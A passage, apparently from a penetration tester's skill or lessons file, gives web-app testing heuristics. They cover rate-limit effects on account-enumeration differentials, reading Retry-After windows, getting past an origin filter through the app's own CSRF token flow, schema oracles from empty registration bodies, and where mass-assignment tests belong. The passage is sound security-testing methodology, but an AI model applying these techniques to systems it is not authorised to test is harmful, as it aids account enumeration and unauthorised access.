sets a cookie may only set a **validation session** (user id only) while every data route still
answers `401`. **Read the session-s own flags** (`is_authenticated`, `is_registered`, `role`,
`scope`) -- **not the status code** -- and **read the cookie names**, because they are the
architecture in one line.

**A `429` in one half of a pair voids the pair.** A differential measured across a server-state
change is not a differential: the first request answers `204`, the rate limiter fires, the second
answers `429` -- and the `429` reads exactly like "this address does not exist". **Measure the
limiter first, space the pair inside its window, INTERLEAVE it (A, B, A, B), and repeat it.** When
the window is longer than your time, the honest answer is a **VOID, not a negative**.

**The rate limiter tells you its own window.** A `429` with a `Retry-After: 504` is a measurement:
the limit is seven failed logins and an eight-minute window. And the decider for "is this endpoint
rate-limited?" is **the `429` itself** -- a lockout is a `401` with a lockout message and is a
DIFFERENT (and better) control. **The reportable defect is an endpoint with NO limit at all.**

**The app's own CSRF helper is the way past a global origin filter.** A filter that answers `403`
on EVERY `POST` proves nothing about the route. The application always ships its own way through:
**fetch the CSRF token, keep the cookies, send the token header and the `Origin`** -- and carry
**the same POST without the token** as the control.

**A bundle-s "parameters" are often a library-s option names** -- `html:` in select2 is a render
callback, `html`/`url` in DOMPurify are its configuration. **A candidate parameter counts only when
it is tied to a request construction.**

**An empty body to a REGISTRATION endpoint cannot create anything**, and its rejection names the
schema -- a free oracle. **And the registration route-s own payload is in the bundle**: read it,
do not guess it. **A field the client deliberately DROPS (here `affiliation`) is a field the server
must DERIVE** -- and that is where a mass-assignment test belongs.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-7-lessons.md` in this skill folder. The ids:

`L-VALIDATIONSESSION`, `L-RATELIMITSTATE`, `L-RETRYAHEADER`, `L-RATELIMITDECIDER`, `L-APPCSREFFLOW`, `L-LIBPARAM`, `L-EMPTYBODYWRITE`
